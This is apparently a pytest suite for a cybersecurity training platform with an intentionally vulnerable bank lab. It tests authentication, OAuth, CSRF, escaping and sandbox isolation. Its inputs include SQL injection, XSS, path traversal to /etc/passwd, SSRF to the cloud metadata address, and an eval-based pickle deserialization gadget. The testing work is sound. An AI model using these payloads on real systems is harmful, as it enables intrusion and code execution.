"""
Security, workflow, and ProCyberLab 2.0 test suite for ROCK BANK LAB Platform.

Run with: python -m pytest -v tests/test_platform.py
"""
import os
import re
import sys
import time
import shutil
import sqlite3
import tempfile
import importlib
from contextlib import closing
from urllib.parse import urlparse, parse_qs

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
ROOT_DIR = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


@pytest.fixture
def pclient(monkeypatch):
    orig_cwd = os.getcwd()
    test_dir = tempfile.mkdtemp(prefix="rockbank_platform_pytest_")
    monkeypatch.chdir(test_dir)
    monkeypatch.setenv("PLATFORM_DB", os.path.join(test_dir, "platform.db"))
    monkeypatch.setenv("PLATFORM_SECRET_FILE", os.path.join(test_dir, ".platform_secret"))
    import app as platform_app
    importlib.reload(platform_app)
    platform_app.app.config["TESTING"] = True
    try:
        with platform_app.app.test_client() as c:
            yield c, platform_app
    finally:
        try:
            monkeypatch.chdir(orig_cwd)
        except Exception:
            os.chdir(orig_cwd)
        shutil.rmtree(test_dir, ignore_errors=True)


def extract_csrf(html_bytes: bytes) -> str:
    html = html_bytes.decode("utf-8", errors="replace")
    m = re.search(r'name="csrf_token"\s+value="([^"]+)"', html)
    assert m, "CSRF token input missing in HTML"
    return m.group(1)


def login_student(c, username="student.demo", password=None, app_mod=None):
    pw = password or app_mod.DEFAULT_STUDENT_PASS
    r_get = c.get("/login")
    tok = extract_csrf(r_get.data)
    return c.post("/login", data={"username": username, "password": pw, "csrf_token": tok}, follow_redirects=False)


def login_instructor(c, app_mod):
    r_get = c.get("/instructor/login")
    tok = extract_csrf(r_get.data)
    return c.post(
        "/instructor/login",
        data={"username": "instructor", "password": app_mod.DEFAULT_INSTRUCTOR_PASS, "csrf_token": tok},
        follow_redirects=False,
    )


def test_platform_startup_and_seed(pclient):
    c, app_mod = pclient
    assert os.path.exists(app_mod.DB)
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT COUNT(*) FROM lab_settings").fetchone()[0] == 20
        assert conn.execute("SELECT COUNT(*) FROM cohorts").fetchone()[0] >= 1
        assert conn.execute("SELECT COUNT(*) FROM platform_users WHERE role='instructor'").fetchone()[0] == 0
        assert conn.execute("SELECT role FROM platform_users WHERE username='student.demo'").fetchone()[0] == "student"


def test_platform_persists_without_reset_and_resets_cleanly(pclient):
    c, app_mod = pclient
    tok = extract_csrf(c.get("/register").data)
    c.post("/register", data={
        "username": "persist_student",
        "full_name": "Persist Student",
        "email": "persist@example.edu",
        "password": "StrongPass@99",
        "accept_terms": "1",
        "csrf_token": tok,
    })
    app_mod.ensure_schema_and_seed()
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT 1 FROM platform_users WHERE username='persist_student'").fetchone() is not None

    app_mod.reset_platform_db()
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT 1 FROM platform_users WHERE username='persist_student'").fetchone() is None
        assert conn.execute("SELECT COUNT(*) FROM platform_users").fetchone()[0] == 1


def test_student_registration_forces_student_role_and_hashes_bcrypt(pclient):
    c, app_mod = pclient
    tok = extract_csrf(c.get("/register").data)
    # Rejects signup if Terms & Conditions checkbox is not ticked
    r_no_terms = c.post("/register", data={
        "username": "alice.sec",
        "full_name": "Alice <script>alert(1)</script>",
        "email": "alice@example.edu",
        "password": "AliceSecurePassword1!",
        "role": "instructor",
        "csrf_token": tok,
    })
    assert r_no_terms.status_code == 200 and b"Terms &amp; Conditions" in r_no_terms.data

    r = c.post("/register", data={
        "username": "alice.sec",
        "full_name": "Alice <script>alert(1)</script>",
        "email": "alice@example.edu",
        "password": "AliceSecurePassword1!",
        "role": "instructor",
        "accept_terms": "1",
        "csrf_token": tok,
    })
    assert r.status_code == 302
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        row = conn.execute("SELECT role, password_hash, terms_accepted_at FROM platform_users WHERE username='alice.sec'").fetchone()
    assert row[0] == "student"
    assert row[1].startswith("$2b$") or row[1].startswith("$2a$")
    assert bool(row[2])


def test_platform_rejects_sqli_and_missing_csrf(pclient):
    c, app_mod = pclient
    r_no_csrf = c.post("/login", data={"username": "instructor", "password": "x"})
    assert r_no_csrf.status_code == 400

    tok = extract_csrf(c.get("/login").data)
    r_sqli = c.post("/login", data={"username": "instructor' --", "password": "anything", "csrf_token": tok})
    assert r_sqli.status_code == 200
    assert b"Invalid username or password" in r_sqli.data


def test_personalized_welcome_navigation_and_real_stats(pclient):
    c, app_mod = pclient
    # Register a custom student and verify real personalized Welcome + real zero baseline stats
    tok = extract_csrf(c.get("/register").data)
    c.post("/register", data={
        "username": "arnab.pro",
        "full_name": "Arnab",
        "email": "arnab.pro@example.edu",
        "password": "ArnabSecurePassword1!",
        "accept_terms": "1",
        "csrf_token": tok,
    })
    r_login = login_student(c, "arnab.pro", "ArnabSecurePassword1!", app_mod)
    assert r_login.status_code == 302 and r_login.headers["Location"] == "/dashboard"

    dash = c.get("/dashboard").data.decode("utf-8")
    assert "Welcome Arnab" in dash
    assert "Lessons Viewed" in dash and "0 / 62" in dash
    assert "Homework Completed" in dash
    assert "Achievements Earned" in dash and "0 / 8" in dash
    assert "SOC Analyst" in dash
    assert "Junior Penetration Tester" in dash
    assert "Junior Defense Specialist" in dash
    assert "Academy Milestone Ladder" in dash

    # Verify all sidebar and topbar pages load 200
    for path in [
        "/career-paths",
        "/career-paths/soc-analyst",
        "/leaderboard",
        "/ctf-events",
        "/achievements",
        "/access-machine",
        "/attack-box",
        "/search?q=sql",
        "/notifications",
        "/labs",
    ]:
        resp = c.get(path)
        assert resp.status_code == 200, f"Expected 200 on {path}, got {resp.status_code}"

    # View and complete one real lab -> verify Lessons Viewed, Homework Completed, and First Blood Achievement update
    lab_html = c.get("/labs/sql_injection").data
    assert app_mod.FLAGS["sql_injection"].encode() not in lab_html
    tok = extract_csrf(lab_html)
    c.post("/labs/sql_injection/submit", data={"flag": app_mod.FLAGS["sql_injection"], "csrf_token": tok})

    dash2 = c.get("/dashboard").data.decode("utf-8")
    assert "1 / 62" in dash2
    assert "1 / 8" in dash2

    # Mark notifications read
    tok_n = extract_csrf(c.get("/notifications").data)
    r_read = c.post("/notifications/read", data={"csrf_token": tok_n}, follow_redirects=True)
    assert r_read.status_code == 200


def test_student_workflow_labs_hints_scoring_and_certificate(pclient):
    c, app_mod = pclient
    r_login = login_student(c, app_mod=app_mod)
    assert r_login.status_code == 302 and r_login.headers["Location"] == "/dashboard"

    set_cookie = " ".join(r_login.headers.getlist("Set-Cookie"))
    assert "HttpOnly" in set_cookie and "SameSite=Lax" in set_cookie

    lab_resp = c.get("/labs/sql_injection")
    tok = extract_csrf(lab_resp.data)
    c.post("/labs/sql_injection/hint", data={"hint_index": "0", "csrf_token": tok})
    assert b"Hint 1:" in c.get("/labs/sql_injection").data

    tok = extract_csrf(c.get("/labs/sql_injection").data)
    c.post("/labs/sql_injection/submit", data={"flag": "FLAG{wrong}", "csrf_token": tok})
    assert b"Incorrect" in c.get("/labs/sql_injection").data

    import re

    # Partial progress: complete all 7 modules of SOC Analyst track FIRST -> auto-mints BAM-SOC immediately while 20/20 stays locked
    soc_mods = app_mod.CAREER_PATHS_BY_SLUG["soc-analyst"]["modules"]
    for slug in soc_mods:
        tok = extract_csrf(c.get(f"/labs/{slug}").data)
        c.post(f"/labs/{slug}/submit", data={"flag": app_mod.FLAGS[slug], "csrf_token": tok})

    # Verify certificate was ALREADY auto-generated on final flag submission before even opening /certificate
    auto_rows = app_mod.get_db().execute(
        "SELECT cert_code, track_slug FROM certificates WHERE track_slug = 'soc-analyst'"
    ).fetchall()
    assert len(auto_rows) == 1 and auto_rows[0]["cert_code"].startswith("BAM-SOC-")

    # Explicit Generate button POST works too
    r_soc_page = c.get("/certificate/soc-analyst")
    tok_gen = extract_csrf(r_soc_page.data)
    r_gen = c.post("/certificate/soc-analyst/generate", data={"csrf_token": tok_gen}, follow_redirects=False)
    assert r_gen.status_code == 302

    r_soc = c.get("/certificate/soc-analyst")
    assert r_soc.status_code == 200
    soc_html = r_soc.data.decode("utf-8")
    assert "Verified Completion Certificate" in soc_html
    assert "SOC Analyst Path" in soc_html
    m_soc = re.search(r"BAM-SOC-[A-F0-9]{8}", soc_html)
    assert m_soc is not None
    assert "qrMatrix" in soc_html and "barcodeBits" in soc_html

    # Master 20/20 must STILL be locked after only 7 labs, and ?preview=1 renders safe watermarked layout without real ID
    r_master_locked = c.get("/certificate/master")
    assert r_master_locked.status_code == 200 and "Completion Certificate Locked" in r_master_locked.data.decode("utf-8")
    r_preview = c.get("/certificate/master?preview=1")
    assert r_preview.status_code == 200 and "SAMPLE-PREVIEW-LOCKED" in r_preview.data.decode("utf-8")

    # Complete remaining labs -> Master VAPT + all 4 career paths unlock!
    for obj in app_mod.OBJECTIVES:
        slug = obj["slug"]
        if slug in soc_mods:
            continue
        tok = extract_csrf(c.get(f"/labs/{slug}").data)
        c.post(f"/labs/{slug}/submit", data={"flag": app_mod.FLAGS[slug], "csrf_token": tok})

    r_cert = c.get("/certificate")
    assert r_cert.status_code == 200
    cert_html = r_cert.data.decode("utf-8")
    assert "Verified Completion Certificate" in cert_html
    assert "cert-canvas" in cert_html
    assert "Download High-Res PNG" in cert_html
    assert "RBL-" in cert_html
    assert "BAM-DEF-" in cert_html and "BAM-JPT-" in cert_html and "BAM-API-" in cert_html

    m_code = re.search(r"RBL-[A-F0-9]{12}", cert_html)
    assert m_code is not None
    v_ok = c.get(f"/verify/{m_code.group(0)}")
    v_body = v_ok.data.decode("utf-8")
    assert v_ok.status_code == 200 and "Verified Authentic" in v_body
    assert "HMAC-SHA256 Signature Valid" in v_body and "CODE-128B" in v_body
    # Public /verify?code=... lookup works for track certs too
    v_lookup = c.get(f"/verify?code={m_soc.group(0)}", follow_redirects=True)
    assert v_lookup.status_code == 200 and "SOC Analyst Path" in v_lookup.data.decode("utf-8")
    assert c.get("/verify/RBL-000000000000").status_code == 404


def test_google_oauth_login_and_safe_account_linking(pclient, monkeypatch):
    c, app_mod = pclient
    monkeypatch.setenv("GOOGLE_CLIENT_ID", "test-client-id")
    monkeypatch.setenv("GOOGLE_CLIENT_SECRET", "test-client-secret")

    class FakeResp:
        def __init__(self, data):
            self._data = data
        def json(self):
            return self._data

    def fake_post(url, data=None, timeout=8):
        assert "oauth2.googleapis.com/token" in url
        return FakeResp({"access_token": "mock_tok_123"})

    user_claims = {"sub": "g-sub-999", "email": "rahul.oauth@example.edu", "email_verified": True, "name": "Rahul"}

    def fake_get(url, headers=None, timeout=8):
        assert "openidconnect.googleapis.com/v1/userinfo" in url
        return FakeResp(user_claims)

    monkeypatch.setattr(app_mod.http_client, "post", fake_post)
    monkeypatch.setattr(app_mod.http_client, "get", fake_get)

    # 1. Start Google OAuth login -> extract state -> hit callback
    r_start = c.get("/auth/google")
    assert r_start.status_code == 302
    qs = parse_qs(urlparse(r_start.headers["Location"]).query)
    state = qs["state"][0]

    r_cb = c.get(f"/auth/google/callback?code=authcode1&state={state}", follow_redirects=False)
    assert r_cb.status_code == 302 and r_cb.headers["Location"] == "/terms-consent"

    # Student cannot bypass /terms-consent onto /dashboard before ticking acceptance
    r_gate = c.get("/dashboard", follow_redirects=False)
    assert r_gate.status_code == 302 and r_gate.headers["Location"] == "/terms-consent"
    consent_page = c.get("/terms-consent")
    assert consent_page.status_code == 200 and b"Accept Terms" in consent_page.data
    c_tok = extract_csrf(consent_page.data)
    r_no_tick = c.post("/terms-consent", data={"csrf_token": c_tok})
    assert r_no_tick.status_code == 200 and b"tick the Terms" in r_no_tick.data
    r_ok_tick = c.post("/terms-consent", data={"accept_terms": "1", "csrf_token": c_tok}, follow_redirects=False)
    assert r_ok_tick.status_code == 302 and r_ok_tick.headers["Location"] == "/dashboard"
    assert "Welcome Rahul" in c.get("/dashboard").data.decode("utf-8")

    # Verify Google password is NEVER stored and password login is rejected
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        row = conn.execute(
            "SELECT username, password_hash, auth_provider, google_sub FROM platform_users WHERE google_sub='g-sub-999'"
        ).fetchone()
    assert row[1] == app_mod.GOOGLE_OAUTH_ONLY_SENTINEL
    assert row[2] == "google"
    assert not app_mod.verify_password("anything", row[1])

    # 2. Log out, sign in with local password account (student.demo), and link a second Google sub
    c.post("/logout", data={"csrf_token": extract_csrf(c.get("/dashboard").data)})
    login_student(c, app_mod=app_mod)
    user_claims.update({"sub": "g-sub-linked", "email": "student.demo@rockbank.local", "email_verified": True, "name": "Demo Student"})
    r_link = c.get("/auth/google/link")
    link_state = parse_qs(urlparse(r_link.headers["Location"]).query)["state"][0]
    r_link_cb = c.get(f"/auth/google/callback?code=authcode2&state={link_state}", follow_redirects=False)
    assert r_link_cb.status_code == 302 and r_link_cb.headers["Location"] == "/profile"

    with closing(sqlite3.connect(app_mod.DB)) as conn:
        prov, gsub = conn.execute(
            "SELECT auth_provider, google_sub FROM platform_users WHERE username='student.demo'"
        ).fetchone()
    assert prov == "linked" and gsub == "g-sub-linked"


def test_instructor_routes_removed_and_solutions_accessible_to_student(pclient):
    c, app_mod = pclient
    login_student(c, app_mod=app_mod)
    for removed in ["/instructor", "/instructor/login", "/instructor/solutions", "/instructor/students"]:
        assert c.get(removed).status_code == 404

    lab_page = c.get("/labs/xxe").data.decode("utf-8")
    assert "Launch Exact Lab Page" in lab_page
    assert "/statements" in lab_page

    sol_page = c.get("/solutions")
    assert sol_page.status_code == 200
    body = sol_page.data.decode("utf-8")
    assert "Solutions &amp; Command Walkthroughs" in body
    assert "Browser / DevTools / Burp Method" in body
    assert "1-Paste Browser Console" in body
    # Anti-cheat: unsolved labs NEVER expose literal FLAG{r0ck_...} answers on /solutions
    for flag_val in app_mod.FLAGS.values():
        assert flag_val not in body
    assert "Where to Capture Flag:" in body
    assert "curl -i" in body
    assert "{BANK}" not in body and "{BANK_PATH}" not in body

    # After solving one lab legitimately, its own captured flag appears there while unsolved labs stay hidden
    csrf_sol = extract_csrf(c.get("/labs/sql_injection").data)
    c.post("/labs/sql_injection/submit", data={"flag": app_mod.FLAGS["sql_injection"], "csrf_token": csrf_sol})
    sol_after = c.get("/solutions").data.decode("utf-8")
    assert app_mod.FLAGS["sql_injection"] in sol_after
    assert app_mod.FLAGS["idor"] not in sol_after

    # Verify cloud sandbox mode dynamically injects the live external URL (/bank) instead of stale localhost:5000
    prev_sbx = os.environ.get("ROCKBANK_CLOUD_SANDBOX")
    prev_pub = os.environ.get("BANK_PUBLIC_URL")
    try:
        os.environ["ROCKBANK_CLOUD_SANDBOX"] = "1"
        os.environ["BANK_PUBLIC_URL"] = "/bank"
        cloud_sol = c.get("/solutions", headers={"X-Forwarded-Host": "rockbank-academy.onrender.com", "X-Forwarded-Proto": "https"}).data.decode("utf-8")
        assert "https://rockbank-academy.onrender.com/bank/login" in cloud_sol
        assert "fetch(&#34;/bank/accounts/1&#34;)" in cloud_sol
        assert "http://127.0.0.1:5000/login" not in cloud_sol
    finally:
        if prev_sbx is None:
            os.environ.pop("ROCKBANK_CLOUD_SANDBOX", None)
        else:
            os.environ["ROCKBANK_CLOUD_SANDBOX"] = prev_sbx
        if prev_pub is None:
            os.environ.pop("BANK_PUBLIC_URL", None)
        else:
            os.environ["BANK_PUBLIC_URL"] = prev_pub


def test_thm_profile_socials_streak_milestones_and_self_reset(pclient):
    c, app_mod = pclient
    login_student(c, app_mod=app_mod)

    dash = c.get("/dashboard").data.decode("utf-8")
    assert "Daily Activity Streak" in dash
    assert "Academy Milestone Ladder" in dash
    assert "hm-dot lvl-" in dash
    # Bottom user card links straight to /profile instead of duplicate Workspace tab
    assert 'class="user-chip " href="/profile"' in dash
    assert "Profile &amp; Socials" not in dash

    p0 = c.get("/profile").data.decode("utf-8")
    assert "0 / 5" in p0 and "+0% Profile Boost" in p0
    assert 'id="toggle-edit-profile"' in p0

    tok = extract_csrf(p0.encode("utf-8"))
    r_upd = c.post("/profile", data={
        "action": "update_info",
        "full_name": "Alex Cyber",
        "email": "alex@university.edu",
        "avatar_url": "/static/avatars/phantom.svg",
        "bio": "Testing OWASP top 20 labs.",
        "languages": "Python, Bash, SQL",
        "github_url": "github.com/alexcyber",
        "linkedin_url": "https://linkedin.com/in/alexcyber",
        "instagram_url": "javascript:alert(1)",
        "csrf_token": tok,
    }, follow_redirects=True)
    assert r_upd.status_code == 200
    prof_html = r_upd.data.decode("utf-8")
    assert "Alex Cyber" in prof_html
    assert "/static/avatars/phantom.svg" in prof_html
    assert "Python" in prof_html and "Bash" in prof_html
    assert "https://github.com/alexcyber" in prof_html
    assert "https://linkedin.com/in/alexcyber" in prof_html
    assert "5 / 5" in prof_html and "+5% Profile Boost" in prof_html and "0 labs + 100 profile" in prof_html
    assert "javascript:alert" not in prof_html

    # Solve 3 Beginner objectives (300 pts) -> unlock Apprentice milestone & answer display
    for slug in ("sql_injection", "idor", "broken_access_control"):
        t_lab = extract_csrf(c.get(f"/labs/{slug}").data)
        c.post(f"/labs/{slug}/submit", data={"flag": app_mod.FLAGS[slug], "csrf_token": t_lab})

    prof2 = c.get("/profile").data.decode("utf-8")
    assert "Apprentice" in prof2
    assert app_mod.FLAGS["idor"] in prof2
    # TryHackMe-style: ONLY solved vulnerabilities render in Solved Vulnerabilities (not unsolved pending rows)
    assert "Solved ROCK Bank Objectives (3 / 20)" in prof2
    assert "Insecure Direct Object Reference (IDOR)" in prof2
    assert "Not submitted yet" not in prof2
    assert "Privilege Escalation via Onboarding Form" not in prof2

    # Regression: /u/<username> MUST render 200 with solved labs too (previously crashed with TypeError on o.number)
    pub_resp = c.get("/u/student.demo")
    assert pub_resp.status_code == 200
    pub_html = pub_resp.data.decode("utf-8")
    assert "#01 SQL Injection Authentication Bypass" in pub_html
    assert "Python" in pub_html and "Bash" in pub_html

    # Self-reset clears active completions while preserving profile, socials, and daily streak
    t_reset = extract_csrf(c.get("/profile").data)
    c.post("/profile/reset-progress", data={"csrf_token": t_reset}, follow_redirects=True)
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT COUNT(*) FROM student_completions WHERE user_id=1").fetchone()[0] == 0
        assert conn.execute("SELECT github_url FROM platform_users WHERE id=1").fetchone()[0] == "https://github.com/alexcyber"
        assert conn.execute("SELECT COUNT(*) FROM daily_activity WHERE user_id=1").fetchone()[0] >= 1


def test_gateway_host_routing_isolation(monkeypatch):
    if ROOT_DIR not in sys.path:
        sys.path.insert(0, ROOT_DIR)
    import gateway

    called = {}

    class FakeUpstreamResp:
        status_code = 200
        content = b"proxied-ok"
        headers = {"Content-Type": "text/plain"}
        raw = None

    def fake_request(method, url, headers=None, data=None, allow_redirects=False, timeout=15):
        called["url"] = url
        return FakeUpstreamResp()

    monkeypatch.setattr(gateway.requests, "request", fake_request)
    with gateway.app.test_client() as gc:
        r1 = gc.get("/dashboard", headers={"Host": "127.0.0.1:8080"})
        assert r1.status_code == 200 and called["url"].startswith(gateway.PLATFORM_UPSTREAM)

        r2 = gc.get("/login", headers={"Host": "bank.rockbank.local:8080"})
        assert r2.status_code == 200 and called["url"].startswith(gateway.BANK_UPSTREAM)

        r3 = gc.get("/static/css/platform.css", headers={"Host": "127.0.0.1:8080"})
        assert r3.status_code == 200 and called["url"].endswith("/static/css/platform.css")


def test_proxyfix_preserves_gateway_oauth_redirect(pclient, monkeypatch):
    c, app_mod = pclient
    monkeypatch.setenv("GOOGLE_CLIENT_ID", "cid-test")
    monkeypatch.setenv("GOOGLE_CLIENT_SECRET", "csec-test")
    monkeypatch.delenv("GOOGLE_REDIRECT_URI", raising=False)
    r = c.get("/auth/google", headers={"X-Forwarded-Host": "127.0.0.1:8080", "X-Forwarded-Proto": "http"}, follow_redirects=False)
    assert r.status_code == 302
    qs = parse_qs(urlparse(r.headers["Location"]).query)
    assert qs["redirect_uri"][0] == "http://127.0.0.1:8080/auth/google/callback"


def test_social_url_sanitization_and_solutions_filter(pclient):
    c, app_mod = pclient
    assert app_mod._safe_social_url("@alexcyber", "instagram.com") == "https://instagram.com/alexcyber"
    assert app_mod._safe_social_url("javascript:alert(1)", "github.com") == ""
    assert app_mod._safe_social_url("data:text/html,hi", "linkedin.com/in") == ""

    login_student(c, app_mod=app_mod)
    filtered = c.get("/solutions?difficulty=Advanced&q=pickle")
    assert filtered.status_code == 200
    body = filtered.data.decode("utf-8")
    assert "Insecure Deserialization" in body
    assert app_mod.FLAGS["insecure_deserialization"] not in body
    assert app_mod.FLAGS["sql_injection"] not in body


def test_google_oauth_rejects_bad_state_and_unverified_email(pclient, monkeypatch):
    c, app_mod = pclient
    monkeypatch.setenv("GOOGLE_CLIENT_ID", "cid-test")
    monkeypatch.setenv("GOOGLE_CLIENT_SECRET", "csec-test")

    r_bad_state = c.get("/auth/google/callback?code=abc&state=wrongstate", follow_redirects=False)
    assert r_bad_state.status_code == 302 and r_bad_state.headers["Location"] == "/login"

    class FakeResp:
        def __init__(self, payload):
            self._p = payload
        def json(self):
            return self._p

    monkeypatch.setattr(app_mod.http_client, "post", lambda *a, **kw: FakeResp({"access_token": "tok"}))
    monkeypatch.setattr(app_mod.http_client, "get", lambda *a, **kw: FakeResp({
        "sub": "unverified-sub",
        "email": "evil@example.com",
        "email_verified": False,
        "name": "Evil User",
    }))
    r_start = c.get("/auth/google")
    state = parse_qs(urlparse(r_start.headers["Location"]).query)["state"][0]
    r_cb = c.get(f"/auth/google/callback?code=abc&state={state}", follow_redirects=False)
    assert r_cb.status_code == 302 and r_cb.headers["Location"] == "/login"
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        assert conn.execute("SELECT 1 FROM platform_users WHERE google_sub='unverified-sub'").fetchone() is None


def test_bank_public_url_split_and_packaging_files(pclient, monkeypatch):
    c, app_mod = pclient
    monkeypatch.setenv("BANK_URL", "http://bank:5000")
    monkeypatch.setenv("BANK_PUBLIC_URL", "http://127.0.0.1:5000")
    st = app_mod.bank_connection_status()
    assert st["bank_internal_url"] == "http://bank:5000"
    assert st["bank_url"] == "http://127.0.0.1:5000"

    for fname in ("docker-compose.yml", ".dockerignore", "SECURITY.md", "install_macos.sh", "install_linux.sh", "install_windows.bat"):
        assert os.path.exists(os.path.join(ROOT_DIR, fname)), f"Missing {fname}"
    for sh in ("install_linux.sh", "start_lab.sh", "stop_lab.sh", "reset_lab.sh", "install_macos.sh", "start_macos.sh", "stop_macos.sh", "reset_macos.sh"):
        raw = open(os.path.join(ROOT_DIR, sh), "rb").read()
        assert b"\r\n" not in raw, f"CRLF found in {sh}"


def test_health_and_instagram_social_follow_and_dm(pclient):
    c, app_mod = pclient
    h = c.get("/health")
    assert h.status_code == 200
    assert h.get_json()["status"] == "ok"

    # Register a second student (friend.alice)
    reg_tok = extract_csrf(c.get("/register").data)
    r_reg = c.post("/register", data={
        "username": "friend.alice",
        "full_name": "Alice Sec",
        "email": "alice@example.edu",
        "password": "Password@999!",
        "accept_terms": "1",
        "csrf_token": reg_tok,
    }, follow_redirects=False)
    assert r_reg.status_code == 302

    # Sign in as student.demo, discover Alice on /community, follow her, send a DM
    login_student(c, app_mod=app_mod)
    comm_html = c.get("/community?q=friend.alice").data.decode("utf-8")
    assert "@friend.alice" in comm_html
    assert "Alice Sec" in comm_html

    prof_alice = c.get("/u/friend.alice")
    assert prof_alice.status_code == 200
    tok = extract_csrf(prof_alice.data)
    with closing(sqlite3.connect(app_mod.DB)) as conn:
        alice_id = conn.execute("SELECT id FROM platform_users WHERE username='friend.alice'").fetchone()[0]

    r_follow = c.post(f"/follow/{alice_id}", data={"csrf_token": tok, "next": "/u/friend.alice"}, follow_redirects=True)
    assert r_follow.status_code == 200
    assert "Unfollow" in r_follow.data.decode("utf-8")

    # Send a message containing XSS characters -> must be escaped on render
    dm_page = c.get("/messages/friend.alice")
    assert dm_page.status_code == 200
    dm_tok = extract_csrf(dm_page.data)
    c.post("/messages/friend.alice", data={
        "body": "Hey Alice <script>alert(1)</script> ready for SQLi?",
        "csrf_token": dm_tok,
    }, follow_redirects=True)

    # Log out & log in as friend.alice -> verify mutual follow creates Friend badge + unread clears on read
    c.post("/logout", data={"csrf_token": extract_csrf(c.get("/dashboard").data)})
    login_tok = extract_csrf(c.get("/login").data)
    c.post("/login", data={"username": "friend.alice", "password": "Password@999!", "csrf_token": login_tok}, follow_redirects=True)

    inbox_html = c.get("/messages").data.decode("utf-8")
    assert "@student.demo" in inbox_html
    chat_html = c.get("/messages/student.demo").data.decode("utf-8")
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in chat_html
    assert "<script>alert(1)</script>" not in chat_html

    with closing(sqlite3.connect(app_mod.DB)) as conn:
        demo_id = conn.execute("SELECT id FROM platform_users WHERE username='student.demo'").fetchone()[0]
    follow_back_tok = extract_csrf(c.get("/u/student.demo").data)
    c.post(f"/follow/{demo_id}", data={"csrf_token": follow_back_tok, "next": "/community?tab=friends"}, follow_redirects=True)
    friends_html = c.get("/community?tab=friends").data.decode("utf-8")
    assert "@student.demo" in friends_html
    assert "Friend" in friends_html


def test_db_compat_sql_helpers():
    if os.path.join(ROOT_DIR, "platform") not in sys.path:
        sys.path.insert(0, os.path.join(ROOT_DIR, "platform"))
    import db_compat

    assert db_compat._replace_qmarks("SELECT * FROM t WHERE a=? AND b='x?' AND c=?") == "SELECT * FROM t WHERE a=%s AND b='x?' AND c=%s"
    assert db_compat._replace_qmarks("INSERT INTO t VALUES (?, '100%')") == "INSERT INTO t VALUES (%s, '100%%')"
    assert "exam_attempts" in db_compat.PG_ID_TABLES
    assert not db_compat.is_postgres_enabled()


def test_wsgi_cloud_and_bank_cloud_sandbox(tmp_path, monkeypatch):
    import base64
    import pickle
    from werkzeug.test import Client
    from werkzeug.wrappers import Response

    monkeypatch.setenv("ROCKBANK_CLOUD_SANDBOX", "1")
    monkeypatch.setenv("ROCKBANK_FLAG_SALT", "test-cloud-secret-salt-2026")
    monkeypatch.setenv("BANK_PUBLIC_URL", "/bank")
    monkeypatch.setenv("PLATFORM_DB", str(tmp_path / "cloud_platform.db"))
    monkeypatch.setenv("BANK_DB", str(tmp_path / "cloud_bank.db"))
    monkeypatch.setenv("BANK_UPLOAD_DIR", str(tmp_path / "cloud_uploads"))
    monkeypatch.setenv("BANK_HOME", os.path.join(ROOT_DIR, "bank"))

    if ROOT_DIR not in sys.path:
        sys.path.insert(0, ROOT_DIR)
    if "wsgi_cloud" in sys.modules:
        del sys.modules["wsgi_cloud"]
    import wsgi_cloud

    client = Client(wsgi_cloud.application, Response)

    # 1. Unified single-port routing: /health -> Academy, /bank/ -> Bank
    assert client.get("/health").status_code == 200
    r_bank_home = client.get("/bank/")
    assert r_bank_home.status_code == 200
    assert "ROCK BANK" in r_bank_home.data.decode("utf-8").upper()

    # 2. Login to /bank/login -> redirect must stay under /bank/dashboard with Path=/bank cookie
    r_login = client.post("/bank/login", data={"username": "arjun.mehta", "password": "Password@123"})
    assert r_login.status_code == 302
    assert r_login.headers["Location"].endswith("/bank/dashboard")

    # 3. Sandbox Path Traversal: archive allowed, /etc/passwd blocked
    assert "FLAG{" in client.get("/bank/statements/download?file=../secrets_store/statement_archive.txt").data.decode("utf-8")
    assert client.get("/bank/statements/download?file=../../etc/passwd").status_code == 403

    # 4. Sandbox SSRF: metadata blocked, internal credit feed works
    r_ssrf_block = client.post("/bank/loans", data={"bureau_url": "http://169.254.169.254/latest/meta-data/"}).data.decode("utf-8")
    assert "Blocked in online sandbox" in r_ssrf_block
    r_ssrf_ok = client.post("/bank/loans", data={"bureau_url": "http://127.0.0.1:5000/internal/credit-feed"}).data.decode("utf-8")
    assert "FLAG{" in r_ssrf_ok

    # 5. Sandbox Pickle Deserialization: gadget detected WITHOUT executing __reduce__ side-effect
    marker = str(tmp_path / "pwned_marker.txt")
    class Gadget:
        def __reduce__(self):
            return (eval, (f"open({marker!r}, 'w').write('RCE')",))

    evil_blob = base64.b64encode(pickle.dumps(Gadget())).decode()
    client.set_cookie("notif_prefs", evil_blob, path="/bank")
    r_pickle = client.get("/bank/notifications")
    bank_mod = sys.modules["rockbank_bank_app"]
    plat_mod = sys.modules["rockbank_platform_app"]
    assert bank_mod.FLAGS == plat_mod.FLAGS
    assert bank_mod.FLAGS["insecure_deserialization"] in r_pickle.data.decode("utf-8")
    assert not os.path.exists(marker), "CRITICAL: __reduce__ must NEVER execute in cloud sandbox!"

    # 6. Sandbox Stored XSS: scoped to visitor sbx_id cookie (isolated between two visitors)
    client.post("/bank/support", data={"subject": "XSS", "body": "<script>alert(9)</script>"})
    assert "<script>alert(9)</script>" in client.get("/bank/support").data.decode("utf-8")

    client2 = Client(wsgi_cloud.application, Response)
    assert client2.post("/bank/login", data={"username": "arjun.mehta", "password": "Password@123"}).status_code == 302
    assert "<script>alert(9)</script>" not in client2.get("/bank/support").data.decode("utf-8")


def test_support_ticket_api_creates_token_and_dispatches_two_emails(pclient, monkeypatch):
    c, app_mod = pclient
    sent_messages = []

    class FakeSMTP:
        def __init__(self, host, port, timeout=10):
            pass
        def __enter__(self):
            return self
        def __exit__(self, *args):
            return False
        def login(self, user, pwd):
            pass
        def send_message(self, msg):
            sent_messages.append(msg)

    monkeypatch.setenv("SMTP_USER", "beamastermind.l4b@gmail.com")
    monkeypatch.setenv("SMTP_PASS", "fake-app-pass")
    monkeypatch.setattr(app_mod.smtplib, "SMTP_SSL", FakeSMTP)

    r_create = c.post(
        "/api/support-tickets",
        json={
            "full_name": "Priya Nair",
            "email": "priya@example.edu",
            "category": "Installation Help",
            "subject": "Docker port conflict",
            "message": "Port 8080 is already used on my laptop, how can I change it?",
        },
        headers={"Origin": "https://be-a-mastermind.onrender.com"},
    )
    assert r_create.status_code == 201
